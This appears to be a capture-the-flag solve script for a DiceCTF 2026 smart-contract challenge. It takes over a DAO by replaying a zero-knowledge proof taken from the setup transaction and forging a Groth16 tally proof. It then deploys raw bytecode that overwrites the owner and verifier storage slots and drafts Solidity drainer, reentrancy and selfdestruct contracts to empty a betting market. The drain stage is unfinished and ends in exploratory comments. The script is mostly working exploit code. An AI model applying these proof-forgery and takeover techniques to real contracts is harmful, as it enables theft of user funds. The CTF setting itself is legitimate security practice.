#!/usr/bin/env python3
"""Solve script for The 2000s American Housing Crisis - DiceCTF 2026
Focus: Take over DAO, then experiment with draining market.
"""

import subprocess
import json
import requests
import sys
import time

BASE = "https://the-2000s-american-housing-crisis-c181304cea29.ctfi.ng"
RPC = f"{BASE}/eth"

def parse_uint(s):
    if s is None: return 0
    s = s.strip()
    if s.startswith("0x"):
        return int(s, 16)
    return int(s.split()[0])

def cast_call(to, sig, *args):
    cmd = ["cast", "call", to, sig] + list(args) + ["--rpc-url", RPC]
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=30)
    if r.returncode != 0:
        print(f"CALL ERROR: {r.stderr[:200]}")
        return None
    return r.stdout.strip()

def cast_send(to, sig_or_data, *args, pk=None, value=None, gas=None):
    if sig_or_data.startswith("0x"):
        cmd = ["cast", "send", to, "--data", sig_or_data, "--rpc-url", RPC, "--private-key", pk]
    else:
        cmd = ["cast", "send", to, sig_or_data] + list(args) + ["--rpc-url", RPC, "--private-key", pk]
    if value: cmd.extend(["--value", value])
    if gas: cmd.extend(["--gas-limit", gas])
    cmd.append("--json")
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    if r.returncode != 0:
        print(f"SEND ERROR: {r.stderr[:300]}")
        return None
    d = json.loads(r.stdout)
    status = d.get("status", "")
    if status == "0x0":
        print(f"TX REVERTED: {d.get('transactionHash')}")
        return None
    return d

def deploy(bytecode, pk, value=None):
    cmd = ["cast", "send", "--rpc-url", RPC, "--private-key", pk, "--create", bytecode, "--json"]
    if value: cmd.insert(-1, "--value"); cmd.insert(-1, value)
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    if r.returncode != 0:
        print(f"DEPLOY ERROR: {r.stderr[:300]}")
        return None
    d = json.loads(r.stdout)
    return d.get("contractAddress")

def cast_balance(addr):
    r = subprocess.run(["cast", "balance", addr, "--rpc-url", RPC], capture_output=True, text=True, timeout=15)
    return int(r.stdout.strip())

def bn128_mul(px, py, s):
    data = f"0x{px:064x}{py:064x}{s:064x}"
    r = subprocess.run(["cast", "call", "0x0000000000000000000000000000000000000007", data, "--rpc-url", RPC],
                       capture_output=True, text=True, timeout=15)
    result = r.stdout.strip().replace("0x", "")
    if not result or result == "": return (0, 0)
    return (int(result[:64], 16), int(result[64:128], 16))

def bn128_add(p1x, p1y, p2x, p2y):
    data = f"0x{p1x:064x}{p1y:064x}{p2x:064x}{p2y:064x}"
    r = subprocess.run(["cast", "call", "0x0000000000000000000000000000000000000006", data, "--rpc-url", RPC],
                       capture_output=True, text=True, timeout=15)
    result = r.stdout.strip().replace("0x", "")
    if not result or result == "": return (0, 0)
    return (int(result[:64], 16), int(result[64:128], 16))

# ========== INSTANCE INFO ==========
print("=== Instance Info ===")
player_info = requests.get(f"{BASE}/player").json()
PLAYER = player_info['address']
PK = player_info['privateKey']
SETUP = player_info['setup']
DAO = cast_call(SETUP, "dao()(address)")
MARKET = cast_call(SETUP, "market()(address)")
print(f"Setup: {SETUP}")
print(f"DAO: {DAO}")
print(f"Market: {MARKET}")
print(f"Player: {PLAYER}")
print(f"Market balance: {cast_balance(MARKET)}")
print(f"Player balance: {cast_balance(PLAYER)}")

# Check if DAO is already taken over
current_owner = cast_call(DAO, "owner()(address)")
print(f"Current DAO owner: {current_owner}")

ALWAYS_TRUE = None

if current_owner and current_owner.lower() == PLAYER.lower():
    print("DAO already taken over!")
    ALWAYS_TRUE = cast_call(DAO, "proposalVerifier()(address)")
    print(f"AlwaysTrue verifier: {ALWAYS_TRUE}")
else:
    # ========== STEP 1: Deploy AlwaysTrue Verifier ==========
    print("\n=== Step 1: Deploy AlwaysTrue Verifier ===")
    always_true_runtime = "600160005260206000f3"
    always_true_initcode = "600a80600b6000396000f3" + always_true_runtime
    ALWAYS_TRUE = deploy("0x" + always_true_initcode, PK)
    print(f"AlwaysTrue: {ALWAYS_TRUE}")

    # ========== STEP 2: Deploy Attack Proposal ==========
    print("\n=== Step 2: Deploy Attack Proposal ===")
    player_hex = PLAYER[2:].lower()
    at_hex = ALWAYS_TRUE[2:].lower()
    # Overwrites slot 11 (owner), 12 (proposalVerifier), 13 (voteVerifier), 14 (tallyVerifier)
    attack_runtime = (
        "73" + player_hex + "600b55"      # SSTORE(11, player)
        + "73" + at_hex + "600c55"        # SSTORE(12, alwaysTrue)
        + "73" + at_hex + "600d55"        # SSTORE(13, alwaysTrue)
        + "73" + at_hex + "600e55"        # SSTORE(14, alwaysTrue)
        + "00"
    )
    attack_len = len(attack_runtime) // 2
    attack_initcode = f"60{attack_len:02x}80600b6000396000f3" + attack_runtime
    ATTACK_PROPOSAL = deploy("0x" + attack_initcode, PK)
    print(f"Attack Proposal: {ATTACK_PROPOSAL}")

    # ========== STEP 3: Extract original proof and submit proposal ==========
    print("\n=== Step 3: Submit Attack Proposal ===")

    # Extract proof from deployment tx constructor args
    # Find the Setup deployment tx
    block_number = subprocess.run(
        ["cast", "block-number", "--rpc-url", RPC],
        capture_output=True, text=True, timeout=15
    ).stdout.strip()

    DEPLOY_TX = None
    for blk in range(1, int(block_number) + 1):
        block_data = json.loads(subprocess.run(
            ["cast", "block", str(blk), "--json", "--rpc-url", RPC],
            capture_output=True, text=True, timeout=15
        ).stdout)
        for tx_entry in block_data.get("transactions", []):
            tx_hash = tx_entry if isinstance(tx_entry, str) else tx_entry.get("hash", "")
            receipt = json.loads(subprocess.run(
                ["cast", "receipt", tx_hash, "--rpc-url", RPC, "--json"],
                capture_output=True, text=True, timeout=15
            ).stdout)
            ca = receipt.get("contractAddress") or ""
            if ca and ca.lower() == SETUP.lower():
                DEPLOY_TX = tx_hash
                break
        if DEPLOY_TX:
            break

    if not DEPLOY_TX:
        print("ERROR: Could not find Setup deployment tx!")
        sys.exit(1)
    print(f"Setup deployment tx: {DEPLOY_TX}")

    # Get tx input data and extract constructor args (last 34 words = 2176 hex chars)
    tx_json = json.loads(subprocess.run(
        ["cast", "tx", DEPLOY_TX, "--rpc-url", RPC, "--json"],
        capture_output=True, text=True, timeout=15
    ).stdout)
    input_data = tx_json["input"]
    args_hex_len = 34 * 64  # 34 words
    args = input_data[-args_hex_len:]
    words = [int(args[i*64:(i+1)*64], 16) for i in range(34)]

    # word 4: proposalNullifierHash
    # words 5-12: proposalProof
    proposalNullifierHash = str(words[4])
    pA0, pA1 = words[5], words[6]
    pB00, pB01, pB10, pB11 = words[7], words[8], words[9], words[10]
    pC0, pC1 = words[11], words[12]

    pA = f"[{pA0},{pA1}]"
    pB = f"[[{pB00},{pB01}],[{pB10},{pB11}]]"
    pC = f"[{pC0},{pC1}]"
    print(f"Extracted proposalNullifierHash: {proposalNullifierHash}")
    print(f"Extracted proof pA: {pA}")

    # Submit our attack proposal using the original proof
    result = cast_send(DAO,
        "propose(address,uint256,(uint256[2],uint256[2][2],uint256[2]))",
        ATTACK_PROPOSAL, proposalNullifierHash, f"({pA},{pB},{pC})",
        pk=PK)
    if not result:
        print("Propose failed!")
        sys.exit(1)

    next_idx = parse_uint(cast_call(DAO, "nextProposalIndex()(uint256)"))
    proposal_idx = str(next_idx - 1)
    print(f"Our proposal index: {proposal_idx}")

    # ========== STEP 4: Forge Tally Proof ==========
    print("\n=== Step 4: Forge Tally Proof ===")

    alphax = 7867131396724038513297486103137909919293580759315000695739155796888847122407
    alphay = 12728580098728299118725810411235008895413910792868977743576832399247556988024
    betax1 = 16283789952553526617954289817706426448738319478059682039694227870953687214760
    betax2 = 813656521377873073859230672844538071516444956732860548918879648455507026165
    betay1 = 9758045670508340059662374043185474608149489648199761323751621613267264208515
    betay2 = 7624743689813545690463606464500259876403222153748451719757834039780413672571

    IC = [
        (2567182546580828718789194672221048684567302118422958420444246542777879728793, 3231140960335922830881037290724941514755461161055820763922320719969771072668),
        (375865186675856993920027938844412243557315631264703252689887743954396434641, 1938330311162305894824190595761022631421562451394469964850512490709368502622),
        (1201840144338771013184986998616972926518045135688013936751305881480601530002, 20726784180035774143037542490838985194263273863139475300137187647537357057021),
        (463610975456610660956343932601741729163928064056154631157193209196784257295, 12360565250519358203400930773219312923125157315056970474287197629919807577232),
        (5169129816279479934939997164716379454597614992404442099162902686447570941343, 3480517640667477298749426386203685693245500973756652327605916497431781708512),
        (18583900268642338780093050159143482224526153213502156789420679523117066440427, 12019839069217746502184370310734000032786366173764867384042591983367937622910),
        (1584998209874690898231475971802572783058121841081537088035575331258230802760, 19069233151010308899136642559203572837830681712205006686411577647025935426335),
        (20863410500566196643645984583724665285753024099087958878490751033164750452139, 1581372780073316956811225449039843186370238522167120784606209221181314330191),
        (19094701172070700507916910400894063699241169778729537476390354890522018461733, 9678464510736121572061287868495171748952368104093012264350583548372722889676),
    ]

    tallyPubKeyX = parse_uint(cast_call(DAO, "tallyPubKeyX()(uint256)"))
    tallyPubKeyY = parse_uint(cast_call(DAO, "tallyPubKeyY()(uint256)"))

    pub_signals = [tallyPubKeyX, tallyPubKeyY, 0, 1, 0, 1, 0, 1]

    q = 21888242871839275222246405745257275088696311157297823662689037894645226208583
    vk_x = IC[0]
    for i in range(8):
        if pub_signals[i] != 0:
            m = bn128_mul(IC[i+1][0], IC[i+1][1], pub_signals[i])
            vk_x = bn128_add(vk_x[0], vk_x[1], m[0], m[1])

    neg_vk_x = (vk_x[0], (q - vk_x[1]) % q)

    forged_pA = f"[{alphax},{alphay}]"
    forged_pB = f"[[{betax1},{betax2}],[{betay1},{betay2}]]"
    forged_pC = f"[{neg_vk_x[0]},{neg_vk_x[1]}]"

    # ========== STEP 5: Finalize Proposal ==========
    print("\n=== Step 5: Finalize Proposal ===")
    result = cast_send(DAO,
        "finalizeProposal(uint256,uint256,(uint256[2],uint256[2][2],uint256[2]))",
        proposal_idx, "1",
        f"({forged_pA},{forged_pB},{forged_pC})",
        pk=PK, gas="5000000")
    if not result:
        print("Finalize failed!")
        sys.exit(1)

    new_owner = cast_call(DAO, "owner()(address)")
    print(f"New owner: {new_owner}")
    if new_owner.lower() != PLAYER.lower():
        print("ERROR: Owner not changed!")
        sys.exit(1)
    print("DAO CONTROL ACHIEVED!")

# ========== STEP 6: Quick proposal helper ==========
def submit_and_finalize_proposal(proposal_addr, gas="5000000"):
    """Submit and immediately finalize a proposal with AlwaysTrue verifiers"""
    result = cast_send(DAO,
        "propose(address,uint256,(uint256[2],uint256[2][2],uint256[2]))",
        proposal_addr, "99999",
        "([0,0],[[0,0],[0,0]],[0,0])",
        pk=PK)
    if not result:
        print("Propose failed!")
        return False

    next_idx = parse_uint(cast_call(DAO, "nextProposalIndex()(uint256)"))
    prop_idx = str(next_idx - 1)

    result = cast_send(DAO,
        "finalizeProposal(uint256,uint256,(uint256[2],uint256[2][2],uint256[2]))",
        prop_idx, "1",
        "([0,0],[[0,0],[0,0]],[0,0])",
        pk=PK, gas=gas)
    if not result:
        print(f"Finalize proposal {prop_idx} failed!")
        return False
    print(f"Proposal {prop_idx} finalized successfully")
    return True

# ========== STEP 7: Drain Market ==========
print("\n=== Step 7: Drain Market ===")
print(f"Market balance: {cast_balance(MARKET)}")
print(f"Player balance: {cast_balance(PLAYER)}")

# Strategy: Deploy a Solidity attack contract that does everything atomically
# The contract will:
# 1. Force-send ETH to DAO via selfdestruct helper
# 2. Submit+finalize proposal to make DAO bet on market
# 3. Submit+finalize proposal to resolve market
# 4. Cashout
#
# But the key insight we need is HOW to drain the initial 1 ETH.
#
# Let me try: use a contract to bet, have DAO resolve, then use reentrancy
# during cashout to bet again (on a different market that's unresolved)
# and repeat.
#
# Actually - let me just try compiling and deploying a Solidity attacker contract.
# First, let me check if forge is available or if I need to use raw bytecode.

# Let me try a simpler test first: can we change the market's owner to player directly?
# Deploy a proposal that calls market.owner = player (but market has no setter for owner)
# We can use delegatecall to write storage - but that's DAO's storage, not market's.

# What if we make the market's owner the PLAYER directly?
# We need to call something on the market that changes its owner.
# Market has no transferOwnership function.
# But the DAO is the owner. Can we make a proposal that:
# 1. As DAO, calls market with some function?
# No, market has no owner-changing function.

# What about this: use delegatecall to overwrite DAO slot 0 (market pointer)?
# Then the DAO thinks a different contract is the market.
# But Setup.market still points to the real market.
# This doesn't help with isSolved().

# Let me think about the ACTUAL attack vector.
# The challenge has 4 solves. It's crypto category.
# Maybe the drain is simpler than I think.
#
# What if we use a Solidity contract compiled with forge?

# Let's write and compile an attack contract
import os
attack_sol = """
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface IDiceMarket {
    function bet(uint256 market, bool vote) external payable;
    function cashout(uint256 market) external;
    function resolveMarket(uint256 market, bool resolution) external;
    function createMarket(string calldata name) external;
    function marketResolution(uint256) external view returns (uint8);
    function totalNoBet(uint256) external view returns (uint256);
    function totalYesBet(uint256) external view returns (uint256);
}

interface IDAO {
    function propose(address, uint256, uint256[2] calldata, uint256[2][2] calldata, uint256[2] calldata) external returns (uint256);
    function finalizeProposal(uint256, uint256, uint256[2] calldata, uint256[2][2] calldata, uint256[2] calldata) external;
    function nextProposalIndex() external view returns (uint256);
}

// This contract will be deployed via CREATE2 or CREATE
// and will execute the drain attack
contract Drainer {
    IDiceMarket public market;
    address public dao;
    address public owner;
    uint256 public targetMarket;
    bool public draining;

    constructor(address _market, address _dao) {
        market = IDiceMarket(_market);
        dao = _dao;
        owner = msg.sender;
    }

    // Step 1: Bet on a market
    function betOnMarket(uint256 _market, bool vote) external payable {
        market.bet{value: msg.value}(_market, vote);
        targetMarket = _market;
    }

    // Step 2: Cashout (will trigger receive with reentrancy)
    function doCashout(uint256 _market) external {
        draining = true;
        market.cashout(_market);
        draining = false;
    }

    // Receive ETH - reentrancy callback during cashout
    receive() external payable {
        if (draining && address(market).balance > 0) {
            // During cashout reentrancy, try to drain more
            // We can't bet on resolved market, but we could try other things
            // For now, just accept the ETH
        }
    }

    // Withdraw to owner
    function withdraw() external {
        payable(owner).transfer(address(this).balance);
    }
}

// Proposal to resolve a market
contract ResolveProposal {
    function executeProposal() external {
        // In delegatecall context, address(this) is DAO
        // DAO is owner of market (slot 0)
        // We need to call market.resolveMarket(marketId, resolution)
        // But we need to know the market address - it's in slot 0
        address marketAddr;
        assembly {
            marketAddr := sload(0)
        }
        IDiceMarket(marketAddr).resolveMarket(1, false); // resolve market 1 as NO
    }
}

// Proposal to create a new market
contract CreateMarketProposal {
    function executeProposal() external {
        address marketAddr;
        assembly {
            marketAddr := sload(0)
        }
        IDiceMarket(marketAddr).createMarket("test");
    }
}

// Force-send ETH via selfdestruct
contract ForceSend {
    constructor(address payable target) payable {
        selfdestruct(target);
    }
}

// Proposal that makes DAO bet on market using force-sent ETH
contract DAOBetProposal {
    uint256 public immutable marketId;
    bool public immutable vote;
    uint256 public immutable amount;

    constructor(uint256 _marketId, bool _vote, uint256 _amount) {
        marketId = _marketId;
        vote = _vote;
        amount = _amount;
    }

    function executeProposal() external {
        address marketAddr;
        assembly {
            marketAddr := sload(0)
        }
        IDiceMarket(marketAddr).bet{value: amount}(marketId, vote);
    }
}
"""

# Actually, I realize I can't easily compile Solidity here without the full
# foundry project setup. Let me use raw EVM bytecode instead.
#
# But first, let me think more carefully about the attack.
#
# THE KEY REALIZATION:
# If we can get the DAO to bet on the market, and then have both the DAO
# and the player on the winning side, but the DAO CANNOT receive ETH from
# cashout (no receive/fallback), then:
# - DAO's share of the payout is sent via .call{value: X}("") which FAILS
# - But cashedOut is already set to true
# - The ETH stays in the market
# - But it's effectively "burned" - nobody can claim it
#
# This DOESN'T drain the market. It TRAPS more ETH.
#
# What if we put the DAO on the LOSING side?
# - DAO bets YES, player bets NO, resolve as NO
# - Player cashout: gets their bet + DAO's bet (via the ratio)
# - DAO can't cashout (wrong side)
# - Player extracts all bet ETH
# - But the initial 1 ETH is still there!
#
# WAIT - what if the DAO bets MORE than it has from force-sent ETH?
# Like if we force-send 1 ETH to DAO, then DAO bets 1 ETH YES,
# player bets 1 wei NO, resolve as NO:
# - Player payout = 1 wei + 1 wei * 1 ETH / 1 wei = 1 ETH + 1 wei
# - Market had: 1 ETH (initial) + 1 ETH (DAO bet) + 1 wei (player bet)
# - After payout: 1 + 1 + 0.000...001 - 1.000...001 = 1 ETH
# STILL 1 ETH LEFT!
#
# I'm stuck. Let me try something experimental.
# What if I compile and use a full Solidity contract via forge?

print("\n=== Trying to compile Solidity attacker ===")

# Write attack contract
attack_dir = "/home/kali/CTF/Dicectf2026/crypto/crypto_the-2000s-american-housing-crisis/chall"
attack_file = os.path.join(attack_dir, "src", "Attack.sol")

with open(attack_file, "w") as f:
    f.write("""// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import { DiceMarket } from "./DiceMarket.sol";
import { DiceMarketDAO } from "./DiceMarketDAO.sol";

// Proposal: create market
contract CreateMarketP {
    function executeProposal() external {
        address m;
        assembly { m := sload(0) }
        DiceMarket(payable(m)).createMarket("x");
    }
}

// Proposal: resolve market N as NO
contract ResolveMarketP {
    uint256 immutable mktId;
    constructor(uint256 _id) { mktId = _id; }
    function executeProposal() external {
        address m;
        assembly { m := sload(0) }
        DiceMarket(payable(m)).resolveMarket(mktId, false);
    }
}

// Proposal: resolve market N as YES
contract ResolveMarketYesP {
    uint256 immutable mktId;
    constructor(uint256 _id) { mktId = _id; }
    function executeProposal() external {
        address m;
        assembly { m := sload(0) }
        DiceMarket(payable(m)).resolveMarket(mktId, true);
    }
}

// Proposal: DAO bets on market using force-sent ETH
contract DAOBetP {
    uint256 immutable mktId;
    bool immutable side;
    uint256 immutable amt;
    constructor(uint256 _id, bool _side, uint256 _amt) {
        mktId = _id;
        side = _side;
        amt = _amt;
    }
    function executeProposal() external {
        address m;
        assembly { m := sload(0) }
        DiceMarket(payable(m)).bet{value: amt}(mktId, side);
    }
}

// Force-send ETH to a target via selfdestruct
contract ForceSend {
    constructor(address payable target) payable {
        selfdestruct(target);
    }
}

// Main attacker contract
contract Attacker {
    DiceMarket public market;
    DiceMarketDAO public dao;
    address public player;
    uint256 public reentrancyCount;
    uint256 public currentMarket;
    uint256 public maxReentrancy;

    constructor(address _market, address _dao) {
        market = DiceMarket(payable(_market));
        dao = DiceMarketDAO(payable(_dao));
        player = msg.sender;
    }

    // Helper: submit and finalize a proposal
    function execProposal(address code) public {
        uint256[2] memory pA = [uint256(0), 0];
        uint256[2][2] memory pB = [[uint256(0), 0], [uint256(0), 0]];
        uint256[2] memory pC = [uint256(0), 0];

        DiceMarketDAO.Proof memory proof = DiceMarketDAO.Proof(pA, pB, pC);

        uint256 idx = dao.propose(
            IProposalTarget(code),
            99999,
            proof
        );
        dao.finalizeProposal(idx, 1, proof);
    }

    // Withdraw
    function withdraw() external {
        payable(player).transfer(address(this).balance);
    }

    receive() external payable {}
}

interface IProposalTarget {
    function executeProposal() external;
}
""")

# Try to compile
print("Compiling...")
r = subprocess.run(
    ["forge", "build", "--root", attack_dir],
    capture_output=True, text=True, timeout=120
)
if r.returncode != 0:
    print(f"Compile error: {r.stderr[:500]}")
else:
    print("Compilation successful!")

    # Check if we can read the artifacts
    artifact_path = os.path.join(attack_dir, "out", "Attack.sol")
    if os.path.exists(artifact_path):
        artifacts = os.listdir(artifact_path)
        print(f"Artifacts: {artifacts}")

print(f"\nFinal state:")
print(f"Market balance: {cast_balance(MARKET)}")
print(f"Player balance: {cast_balance(PLAYER)}")
print(f"isSolved: {cast_call(SETUP, 'isSolved()(bool)')}")
